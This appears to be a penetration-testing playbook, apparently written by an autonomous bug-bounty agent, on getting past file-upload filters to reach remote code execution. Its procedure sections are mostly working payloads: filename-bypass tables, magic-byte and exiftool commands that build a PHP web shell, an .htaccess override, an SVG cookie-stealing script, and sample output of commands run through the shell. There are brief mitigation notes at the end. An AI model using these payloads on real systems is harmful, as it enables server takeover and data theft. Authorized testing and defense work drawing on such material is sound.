# File Upload Bypass → RCE Chain

**Category:** Web Application
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Required permissions: permission to upload arbitrary file types to the target.
- Legal note: [Reference to program's authorized testing policy]

## 2. Overview
File upload functionality is a common entry point for Remote Code Execution. Attackers bypass extension filters, Content-Type checks, and magic-byte validation to upload a web shell. Once executed on the server, the attacker gains command execution. Techniques include double extensions, case manipulation, `.htaccess` override, SVG XSS, polyglot files, and race-condition upload-then-execute. The chain typically requires understanding the server's file-handling logic (e.g., PHP as `mod_php`, `php-fpm`, or via `.user.ini`).

## 3. Required Tools & Versions

| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| curl | v7.68+ | `apt install curl` | [curl.se](https://curl.se) |
| python3 | 3.8+ | `apt install python3` | [python.org](https://python.org) |
| Burp Suite | 2023.1+ | Download from site | [PortSwigger](https://portswigger.net/burp) |

## 4. Step-by-Step Procedure

### 4.1 — Extension Bypass Table

| Technique | Payload | Condition |
|-----------|---------|-----------|
| Double extension | `shell.jpg.php`, `shell.php.jpg` | Server checks from start or end |
| Case swap | `shell.pHp`, `shell.PhP` | Case-insensitive check on server extension list |
| .phtml / .phar | `shell.phtml`, `shell.phar` | Only `.php` is blacklisted |
| Null byte (legacy) | `shell.php%00.jpg` | Old PHP < 5.3.4 |
| Trailing chars | `shell.php.`, `shell.php. .` | Windows trailing-dot/space handling |
| Special chars | `shell.php::$DATA` | Windows NTFS alternate data stream |
| .htaccess | `.htaccess` | Apache config override upload |

### 4.2 — Content-Type Spoof
```
Content-Type: image/jpeg
```

Some servers also check `Content-Type` from the multipart body. Use `image/png`, `image/gif`, `application/pdf`.

### 4.3 — Magic Byte Bypass
Prepend magic bytes to the payload before the shell code:

```bash
# GIF89a
echo -n 'GIF89a' > shell.php && echo '<?php system($_GET["cmd"]); ?>' >> shell.php

# PNG
printf '\x89PNG\r\n\x1a\n' > shell.php

# JPEG
printf '\xff\xd8\xff\xe0' > shell.php
```

### 4.4 — .htaccess Upload (Apache)
If `.htaccess` uploads are allowed and `AllowOverride` is enabled:

```
AddType application/x-httpd-php .txt
```

Then upload `shell.txt` containing PHP code — Apache will execute it as PHP.

### 4.5 — SVG XSS via File Upload
```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <script>alert(document.cookie)</script>
</svg>
```

### 4.6 — Polyglot (Image + PHP)
Use `exiftool` or `exiv2` to embed PHP code inside EXIF metadata of a valid image, then rename to `.php`. Example:

```bash
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
mv image.jpg image.php
```

### 4.7 — Race Condition (Upload + Execute)
If the file is stored temporarily before validation:

1. Upload a PHP shell.
2. Simultaneously send requests to the temporary path (e.g., `/tmp/phpXXXXXX`).
3. If the race window is hit, the shell executes before deletion.

> **Tip:** Check `Content-Disposition` filename handling — some servers only check the `filename` in the header but save using a different parameter. For Apache, always check if `AllowOverride` is enabled before attempting `.htaccess` uploads.

## 5. Verification & Validation
- Access the uploaded file in the browser — if PHP code executes, the shell is live.
- For non-PHP targets, test with a benign file (e.g., `<%= 7*7 %>` for ERB, `{{7*7}}` for Jinja2).

**Sample output (redacted):**
```
$ curl http://target/uploads/shell.php?cmd=id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## 6. Impact Assessment
- **CWE:** CWE-434 (Unrestricted Upload of File with Dangerous Type)
- **CVSS v3.1:** 9.8 (Critical) — AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
- **Real-world consequences:** Full remote code execution, server takeover, data exfiltration, lateral movement.

## 7. Mitigation & Defense Recommendations
- **Short-term:** Validate file extension against an allowlist (not blocklist); store files outside webroot; serve user-uploaded files from a separate domain.
- **Long-term:** Use a dedicated file-storage service (S3, GCS) with no-execute policy; scan uploaded content with AV/malware scanners; never execute user-uploaded files.

## 8. Rule Mapping

| Internal Rule ID | Description |
|------------------|-------------|
| Rule-7.6 | Prove impact beyond technically possible — require verified RCE with command output |

## 9. References
[^1]: OWASP File Upload — https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload
[^2]: PayloadsAllTheThings File Upload — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files
[^3]: PortSwigger File Upload — https://portswigger.net/web-security/file-upload
[^4]: .htaccess upload to RCE — https://www.exploit-db.com/docs/english/45098-file-upload-restrictions-bypass.pdf
